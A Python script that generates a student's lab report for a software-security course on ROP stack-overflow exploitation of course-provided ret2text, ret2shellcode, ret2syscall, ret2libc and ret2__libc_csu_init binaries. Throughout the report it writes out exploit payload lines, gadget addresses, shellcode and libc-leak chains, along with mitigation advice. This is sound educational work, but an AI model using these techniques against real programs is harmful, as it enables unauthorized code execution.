#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""生成《软件与系统安全》实验2A 报告 docx。"""
import os
from docx import Document
from docx.shared import Pt, RGBColor, Cm
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.oxml.ns import qn

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, '付博宇_202628013229162_ex2A_report.docx')

doc = Document()


def sf(run, latin='Times New Roman', east='宋体', size=None, bold=None, color=None):
    """安全设置 run 的字体（含中文字体）。"""
    run.font.name = latin
    rpr = run._element.get_or_add_rPr()
    rfonts = rpr.get_or_add_rFonts()
    rfonts.set(qn('w:eastAsia'), east)
    if size is not None:
        run.font.size = Pt(size)
    if bold is not None:
        run.bold = bold
    if color is not None:
        run.font.color.rgb = color


normal = doc.styles['Normal']
normal.font.name = 'Times New Roman'
normal.font.size = Pt(11)
normal._element.get_or_add_rPr().get_or_add_rFonts().set(qn('w:eastAsia'), '宋体')


def h(text, level=1):
    p = doc.add_heading('', level=level)
    sf(p.add_run(text), east='黑体', color=RGBColor(0, 0, 0))
    return p


def para(text, bold=False, size=11):
    p = doc.add_paragraph()
    sf(p.add_run(text), bold=bold, size=size)
    return p


def code(text):
    p = doc.add_paragraph()
    sf(p.add_run(text), latin='Consolas', east='宋体', size=9)
    p.paragraph_format.left_indent = Cm(0.5)
    p.paragraph_format.space_after = Pt(2)
    return p


# ============ 封面 ============
for _ in range(3):
    doc.add_paragraph()
t = doc.add_paragraph(); t.alignment = WD_ALIGN_PARAGRAPH.CENTER
sf(t.add_run('《软件与系统安全》实验报告'), east='黑体', size=22, bold=True)
t2 = doc.add_paragraph(); t2.alignment = WD_ALIGN_PARAGRAPH.CENTER
sf(t2.add_run('实验 2A：基于栈溢出的 ROP 利用（Linux）'), east='黑体', size=16, bold=True)
doc.add_paragraph()
for line in ['姓名：付博宇', '学号：202628013229162', '课程：软件与系统安全']:
    p = doc.add_paragraph(); p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    sf(p.add_run(line), size=14)
doc.add_page_break()

# ============ 1. 实验目的与环境 ============
h('一、实验目的与环境', 1)
h('1.1 实验目的', 2)
para('通过本次实验，深入理解以下内容：')
for s in [
    '① 二进制程序 ELF 的结构以及装入过程，掌握 readelf/objdump/nm 等静态分析工具；',
    '② 现代操作系统的虚拟内存空间布局，理解栈、堆、代码段、数据段、动态链接库的映射关系；',
    '③ 二进制防护手段（RELRO、Stack Canary、NX、PIE、ASLR）的原理与防护目的；',
    '④ ROP（Return-Oriented Programming，返回导向编程）攻击原理，及其对 NX 的绕过；',
    '⑤ 6 道基础 ROP 题目（ret2text / ret2shellcode / ret2syscall / ret2libc1/2/3）的漏洞利用；',
    '⑥ 拓展题 level5（ret2__libc_csu_init，64 位万能 gadget）的分析与利用，并形成 4 页以上的报告。',
]:
    para(s)
h('1.2 实验环境', 2)
para('虚拟机：Ubuntu 22.04.5 LTS x86_64（VMware，内核 6.8.0-60-generic），系统 glibc 2.35（32/64 位）。')
para('工具链：GCC 11.4.0、GDB 12.1、Python 3.10.12、pwntools 4.15.1、ROPgadget 7.7。')
para('题目运行库：6 道基础题使用系统 32 位 glibc 2.35；拓展题 level5 使用题目提供的 glibc 2.23（libc.so）及配套加载器 ld-2.23.so。')
h('1.3 材料来源', 2)
para('题目与讲解材料来自课程《软件与系统安全》实验 2 讲解 PDF；题目二进制及 level5 源码由课程提供；'
     'ROP 原理与例题思路参考 CTF-wiki（https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/）。')
doc.add_page_break()

# ============ 2. 静态检查 ============
h('二、ELF 与防护机制静态检查', 1)
para('使用 pwntools 的 checksec 与 readelf 对全部题目做静态检查，结果如下（NX 由 GNU_STACK 段标记判断）：')
table = doc.add_table(rows=1, cols=7)
table.style = 'Light Grid Accent 1'
hdr = table.rows[0].cells
for i, t in enumerate(['程序', '架构', 'RELRO', 'Canary', 'NX', 'PIE', '说明']):
    hdr[i].text = t
rows = [
    ['ret2text', 'i386', 'Partial', '无', '开启', '否', '动态链接，含后门 secure()'],
    ['ret2shellcode', 'i386', 'Partial', '无', '关闭', '否', '栈可执行（GNU_STACK=RWE）'],
    ['ret2syscall', 'i386', 'Partial', '无', '开启', '否', '静态链接，无 system'],
    ['ret2libc1', 'i386', 'Partial', '无', '开启', '否', '导入 system，含 /bin/sh'],
    ['ret2libc2', 'i386', 'Partial', '无', '开启', '否', '导入 system，无 /bin/sh'],
    ['ret2libc3', 'i386', 'Partial', '无', '开启', '否', '无 system，无 /bin/sh'],
    ['level5', 'amd64', 'Partial', '无', '开启', '否', '64 位，read 越界'],
    ['libc.so', 'amd64', 'Partial', '有', '开启', 'PIE', 'glibc 2.23（供 level5）'],
]
for r in rows:
    cells = table.add_row().cells
    for i, v in enumerate(r):
        cells[i].text = v
para('')
h('2.1 防护机制说明', 2)
for s in [
    'RELRO：重定位只读。全部题目为 Partial RELRO，意味着 .got.plt 仍可写，可用于 got 覆写类攻击。',
    'Stack Canary：全部题目均未开启，返回地址前无 cookie，可直接溢出覆盖返回地址。',
    'NX/DEP：除 ret2shellcode 外均开启 NX，栈不可执行，需用 ROP 复用代码段或 libc；ret2shellcode 的 GNU_STACK 为 RWE，栈可执行。',
    'PIE：全部题目均为非 PIE（EXEC），代码/数据段基址固定，便于直接引用固定地址。',
    'ASLR：系统默认开启，影响栈与共享库基址；基础题中 ret2libc3 通过 got 泄露 libc 基址绕过，ret2shellcode 关闭 ASLR 后跳转栈。',
]:
    para(s)
doc.add_page_break()

# ============ 3. 基础题 ============
h('三、基础题逐题记录', 1)
para('以下 6 题缓冲区到返回地址的偏移均为 112 字节（由 gdb + cyclic 实测得到，帧结构为 and esp,0xfffffff0; sub esp,0x80，'
     '缓冲区位于 esp+0x1c）。')

h('3.1 ret2text', 2)
para('条件：NX 开启、无 canary、非 PIE。程序含 secure() 函数，其中存在一条 system("/bin/sh") 的调用路径（0x804863a）。', bold=True)
para('原理：ret2text 即"返回到代码段"。程序自身已经含有可用的 system("/bin/sh") 指令片段，只需把返回地址覆盖为该片段地址，'
     '无需注入任何代码即可获得 shell，是对 NX 最简单直接的一次演示。')
para('关键地址：溢出偏移 112；跳转目标 0x804863a（mov [esp],0x8048763; call system）。')
code('payload = b"A"*112 + p32(0x804863a)')
para('结果：成功执行 system("/bin/sh")，回显 "PWNED_1000"（uid=1000）。')

h('3.2 ret2shellcode', 2)
para('条件：NX 关闭（GNU_STACK=RWE，栈可执行）、无 canary、非 PIE。', bold=True)
para('原理：由于栈可执行，直接把 execve("/bin/sh") 的 shellcode 写入栈缓冲区并跳转过去执行。'
     '因系统 ASLR 默认开启，需先关闭 ASLR（pwntools 的 aslr=False 等价于 setarch -R）使栈地址可预测。')
para('缓冲区地址的确定：通过 /proc/<pid>/stat 的 startstack 字段动态计算，buffer = startstack - 0x124（0x124 为 startstack '
     '到 main 局部缓冲区的固定偏移，由 gdb 实测得到）。')
code('shellcode = asm(shellcraft.sh())            # 44 字节 execve("/bin/sh")')
code('buf = startstack - 0x124')
code('payload = b"\\x90"*32 + shellcode + b"A"*(112-32-44) + p32(buf+0x10)')
para('失败与排查（本人在实际操作中的两个关键问题）：')
para('① 栈地址标定错误：最初用 gdb（set disable-randomization on）测得的缓冲区地址直接硬编码，结果与 pwntools '
     '（setarch -R）实际运行的栈布局不一致而崩溃。原因是 argv[0] 与环境变量长度不同会导致栈布局整体偏移。'
     '改为运行时读取 /proc/<pid>/stat 动态计算，并保持 argv[0] 为相对路径 "./ret2shellcode"，问题解决。')
para('② shellcode 自覆盖：最初 NOP 雪橇取 56 字节，shellcode 落在 buf+56 处，其自身 push "/bin///sh"、argv 数组等'
     '（最深写到 buf+88）恰好覆盖了 shellcode 尾部，导致执行到 offset 0x23 时 SIGILL（非法指令）。'
     '把 NOP 雪橇缩短为 32 字节，使 shellcode 与栈指针之间留出足够空隙，问题解决。')
para('结果：成功执行 shellcode，回显 "PWNED_1000"。')

h('3.3 ret2syscall', 2)
para('条件：静态链接、NX 开启、无 canary、非 PIE；程序不含 system，也不允许 shellcode。', bold=True)
para('原理：NX 开启时无法执行栈上代码，但可以通过 ROP 拼凑系统调用。目标为 execve("/bin/sh",0,0)：'
     '即 eax=0xb、ebx="/bin/sh"、ecx=0、edx=0、int 0x80。静态链接的二进制中 gadget 丰富，"/bin/sh" 字符串也存在于静态库内部。')
para('关键地址：pop eax;ret = 0x080bb196；pop edx;pop ecx;pop ebx;ret = 0x0806eb90；int 0x80 = 0x08049421；"/bin/sh" = 0x080be408。')
code('payload = b"A"*112 + p32(pop_eax_ret)+p32(0xb) + p32(pop_edx_ecx_ebx_ret)+p32(0)+p32(0)+p32(binsh) + p32(int_0x80)')
para('结果：成功调用 execve 获得 shell，回显 "PWNED_1000"。')

h('3.4 ret2libc1', 2)
para('条件：NX 开启、无 canary、非 PIE；程序导入 system@plt，且存在 "/bin/sh" 字符串。', bold=True)
para('原理：ret2libc 即返回到 libc 中的函数。本题最简单：直接 ret 到 system@plt，并把 "/bin/sh" 的地址作为参数压栈。')
para('关键地址：system@plt = 0x8048460；"/bin/sh" = 0x8048720。')
para('失败与排查：secure() 函数中实际调用的是 system("shell!?")（0x804872b 处的干扰串），若误把 0x804872b 当作 "/bin/sh"，'
     '会得到 "sh: shell!?: not found" 后崩溃。真正的 "/bin/sh" 位于 0x8048720（用 pwntools search(b"/bin/sh") 定位）。')
code('payload = b"A"*112 + p32(system_plt) + p32(0xdeadbeef) + p32(binsh)')
para('结果：成功调用 system("/bin/sh")，回显 "PWNED_1000"。')

h('3.5 ret2libc2', 2)
para('条件：NX 开启、无 canary、非 PIE；导入 system@plt，但程序中不含 "/bin/sh" 字符串。', bold=True)
para('原理：程序没有 "/bin/sh"，就先调用 gets 把 "/bin/sh" 写入可写的 .bss 段，再调用 system(bss)。'
     'ROP 链：gets(bss) -> 返回 system -> system(bss)。')
para('关键地址：gets@plt = 0x8048460；system@plt = 0x8048490；bss = 0x804a080。')
code('payload = b"A"*112 + p32(gets_plt) + p32(system_plt) + p32(bss) + p32(bss)')
code('p.sendline(payload); p.sendline(b"/bin/sh\\x00")   # 第二行输入写入 bss')
para('结果：成功写入并调用 system("/bin/sh")，回显 "PWNED_1000"。')

h('3.6 ret2libc3', 2)
para('条件：NX 开启、无 canary、非 PIE、ASLR 开启；既不导入 system，也没有 "/bin/sh"。', bold=True)
para('原理：这是"泄露 libc 基址"的典型题目。利用 puts@plt 输出 puts@got 中已解析的 puts 真实地址（动态链接下 got 已填入运行时地址），'
     '据此减去 puts 在 libc 中的偏移得到 libc 基址，进而算出 system 与 "/bin/sh" 的真实地址，二次溢出调用 system("/bin/sh")。')
para('关键地址：puts@plt = 0x8048460；puts@got = 0x804a018；main = 0x8048618；'
     'libc(2.35 i386)：puts = 0x727d0、system = 0x47cd0、"/bin/sh" = 0x1b90d5。')
code('payload1 = b"A"*112 + p32(puts_plt) + p32(main) + p32(puts_got)   # 泄露 puts 地址并返回 main')
code('libc_base = leak - libc.symbols["puts"]')
code('payload2 = b"A"*104 + p32(system) + p32(0xdeadbeef) + p32(binsh)  # 二次调用 system')
para('失败与排查：第二阶段偏移应为 104 而非 112。第一阶段 main 是被 __libc_start_main 正常 call 进入的；'
     '第二阶段 main 是被 ROP 链 ret 重入的，两次进入时栈对齐不同，经 and esp,0xfffffff0 对齐后缓冲区相对返回地址偏移相差 8 字节，'
     '仍用 112 会导致返回地址落在填充的 "AAAA" 上（崩溃 EIP=0x41414141），改用 104 后成功。')
para('结果：成功泄露 libc 并二次调用 system("/bin/sh")，回显 "PWNED_1000"。')
doc.add_page_break()

# ============ 4. 拓展题 ============
h('四、拓展题：level5（ret2__libc_csu_init，64 位）', 1)
h('4.1 题目来源与源码分析', 2)
para('题目来自 CTF-wiki 高级 ROP 部分的 ret2__libc_csu_init 例题，课程提供二进制 level5 与源码 level5.c：')
code('void vulnerable_function() {')
code('    char buf[128];')
code('    read(STDIN_FILENO, buf, 512);   // 越界：buf 仅 128 字节，却最多读 512 字节')
code('}')
code('int main() {')
code('    write(STDOUT_FILENO, "Hello, World\\n", 13);')
code('    vulnerable_function();')
code('}')
para('漏洞：vulnerable_function 中 read 最多读入 512 字节，而 buf 只有 128 字节，存在明显栈溢出，且无 canary、非 PIE、NX 开启。')
para('难点：这是 64 位程序。32 位下参数全部压栈，ROP 链直接拼即可；但 64 位参数通过寄存器传递（rdi/rsi/rdx/rcx/r8/r9），'
     '而二进制中通常没有"pop rdx ; ret"这类能同时控制 rdx、rsi 的单个 gadget，导致难以构造带三参数的函数调用。')
h('4.2 万能 gadget：__libc_csu_init', 2)
para('反汇编 level5 的 __libc_csu_init（0x4005c0）可得两端可利用的片段：')
code('0x40061a (csu_end):   pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret')
code('0x400600 (csu_front): mov rdx, r13; mov rsi, r14; mov edi, r15d;')
code('                       call QWORD PTR [r12+rbx*8]; add rbx, 1; cmp rbx, rbp;')
code('                       jne 0x400600; add rsp, 8; pop rbx..r15; ret')
para('用法：先 ret 到 csu_end 依次 pop 出 rbx=0、rbp=1、r12=被调函数指针所在地址、r13=rdx、r14=rsi、r15=edi(低 32 位)，'
     '再进入 csu_front：把 r13/r14/r15d 送入 rdx/rsi/edi，并 call [r12+rbx*8]（间接调用任意函数指针）。'
     '由于 rbx=0、rbp=1，循环执行一次后落到末尾的 add rsp,8 + 6 个 pop + ret，后面补 0x38 字节填充再放下一段返回地址即可。'
     '这样就获得了一组可同时设置 rdx/rsi/edi 并间接 call 的"万能 gadget"。')
h('4.3 实验过程', 2)
para('① 泄露 write 地址：利用万能 gadget 调用 write(1, write_got, 8)，把 write@got 中已解析的 write 真实地址打印 8 字节，随后返回 main。')
code('csu(0, 1, write_got, 8, write_got, 1, main)   # write(1, write_got, 8)')
code('write_addr = u64(sh.recv(8))')
code('libc_base  = write_addr - libc.symbols["write"]   # 2.23: write = 0xf7280')
para('② 计算 execve 地址并写入 bss：execve = libc_base + 0xcc770。再用万能 gadget 调用 read(0, bss, 16)，'
     '把 execve 地址（8 字节）与 "/bin/sh\\x00"（8 字节）写入 .bss。')
code('csu(0, 1, read_got, 16, bss, 0, main)        # read(0, bss, 16)')
code('sh.send(p64(execve_addr) + b"/bin/sh\\x00")')
para('③ 触发 execve：把 [bss] 当作函数指针调用（即 execve），rdi=bss+8 指向 "/bin/sh"，rsi=rdx=0，最终 execve("/bin/sh",0,0)。')
code('csu(0, 1, bss, 0, 0, bss+8, main)           # call [bss]=execve, rdi=bss+8')
para('运行库说明：题目提供的 libc.so 为 glibc 2.23，与虚拟机系统 glibc 2.35 不同。为忠实复现题目原始运行环境，'
     '下载了 Ubuntu 16.04 的 libc6 包并提取配套加载器 ld-2.23.so，以 LD_PRELOAD=./libc.so 配合该加载器运行 level5，'
     '从而保证偏移量（write=0xf7280、execve=0xcc770 等）与题目一致。')
h('4.4 结果', 2)
para('成功泄露 libc 基址并完成二次调用，execve("/bin/sh") 弹出 shell，回显 "PWNED_<pid>"。')
h('4.5 方法总结', 2)
for s in [
    '① 64 位参数传递由寄存器完成，缺少直接控制 rdx/rsi 的 gadget 时，__libc_csu_init 的循环体是通用解法：'
      '它把 r13/r14/r15d 分别送入 rdx/rsi/edi，并支持通过 r12 间接 call 任意函数指针。',
    '② 通用思路仍是"先泄露 libc 基址、再二次利用"：leak 用 write/puts 输出 got 表，得到 libc 基址后所有函数与字符串地址均可算出。',
    '③ 由于 edi 只取 r15d 的低 32 位，直接传 libc 内 64 位地址不可行；把函数指针与 "/bin/sh" 写入固定低地址的 .bss 段再间接调用是稳妥做法。',
    '④ 题目运行库版本（glibc 2.23）与系统版本（2.35）不一致时，必须使用配套加载器与 libc 复现，否则偏移量全部错位。',
]:
    para(s)
doc.add_page_break()

# ============ 5. 防护机制比较与修复 ============
h('五、防护机制比较与修复建议', 1)
h('5.1 各题防护与绕过手段对照', 2)
t2 = doc.add_table(rows=1, cols=4)
t2.style = 'Light Grid Accent 1'
for i, t in enumerate(['题目', '开启的防护', '被绕过的防护', '攻击手段']):
    t2.rows[0].cells[i].text = t
for r in [
    ['ret2text', 'NX', 'NX', '返回到代码段已有 system("/bin/sh")'],
    ['ret2shellcode', '（NX 关闭）', '无', '注入 shellcode 并跳转栈'],
    ['ret2syscall', 'NX', 'NX', 'ROP 拼 execve 系统调用'],
    ['ret2libc1/2', 'NX、ASLR', 'NX', 'ret 到 system@plt'],
    ['ret2libc3', 'NX、ASLR', 'NX、ASLR', '泄露 libc 基址 + 二次调用'],
    ['level5', 'NX、ASLR', 'NX、ASLR', '__libc_csu_init 万能 gadget + leak'],
]:
    c = t2.add_row().cells
    for i, v in enumerate(r):
        c[i].text = v
para('')
h('5.2 修复建议', 2)
for s in [
    '① 开启 Stack Canary：函数入口/出口加入 cookie 校验，溢出覆盖返回地址时会同时破坏 cookie 而被检测到，可防住上述全部基础栈溢出。',
    '② 开启 PIE + 全量 RELRO：PIE 使代码/数据段基址随机化，攻击者无法直接引用固定地址；Full RELRO 使 got 只读，防 got 覆写。',
    '③ 开启 NX 并关闭栈执行：ret2shellcode 题目即因 GNU_STACK=RWE 才可注入执行，正常编译默认应保持 NX。',
    '④ 使用安全的输入函数：把 gets 换成 fgets/read 并限制长度、检查返回值。level5 的越界根因是 read 上限 512 大于缓冲区 128，'
      '修复时应将读取上限约束为 sizeof(buf) 并检查返回值。',
    '⑤ 对 level5 这类 64 位程序，即使有 csu gadget 也需先泄露基址，若同时开启 PIE+Canary+Full RELRO 并消除越界，攻击面将大幅收窄。',
]:
    para(s)
doc.add_page_break()

# ============ 6. 复现与仓库 ============
h('六、Git 仓库与复现环境说明', 1)
h('6.1 复现步骤', 2)
for s in [
    '① 在 Ubuntu 22.04 x86_64 中安装依赖：sudo apt install -y python3-pip gdb gcc-multilib libc6-dev-i386；pip3 install --user pwntools ROPgadget。',
    '② 把 input/ 目录（7 个题目二进制 + libc.so + ld-2.23.so）与 exploits/ 目录（7 个 exp 脚本）放到同一目录。',
    '③ 依次运行：cd exploits && python3 01_ret2text.py … 07_level5.py，每个脚本都会打印出 "PWNED" 证明已获得 shell。',
    '④ ret2libc3 与 level5 依赖本机 libc 偏移，已在脚本中用 pwntools ELF 自动解析；level5 使用题目提供的 glibc 2.23 与加载器。',
]:
    para(s)
h('6.2 仓库与提交材料', 2)
para('Git 仓库：https://github.com/fby211/exp2a（所有 exploit 源码、报告与静态检查记录均在仓库中有完整提交记录）。')
para('提交目录结构：付博宇_202628013229162_EX2A/ 下含 付博宇_202628013229162_ex2A_src（源码）、'
     '付博宇_202628013229162_ex2A_play.mp4（演示视频）、付博宇_202628013229162_ex2A_report.pdf/docx（本报告）。')

doc.save(OUT)
print('saved', OUT)
